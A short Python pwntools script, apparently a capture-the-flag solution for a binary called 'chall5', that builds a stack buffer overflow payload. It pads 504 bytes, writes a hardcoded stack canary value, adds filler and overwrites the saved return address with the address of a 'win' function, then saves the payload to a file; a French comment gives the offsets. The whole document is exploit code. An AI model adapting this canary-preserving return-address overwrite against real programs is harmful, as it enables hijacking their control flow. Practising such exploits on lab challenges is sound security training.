from pwn import *
exe = context.binary = ELF('./chall5')

win = exe.symbols["win"]
canary = 0x400b8300

# depuis username : canary à l'offset 504, saved EIP à 520
payload  = b"A" * 504
payload += p32(canary)
payload += b"B" * 12
payload += p32(win)       # win
open("tentative.in","wb").write(payload + b"\n")
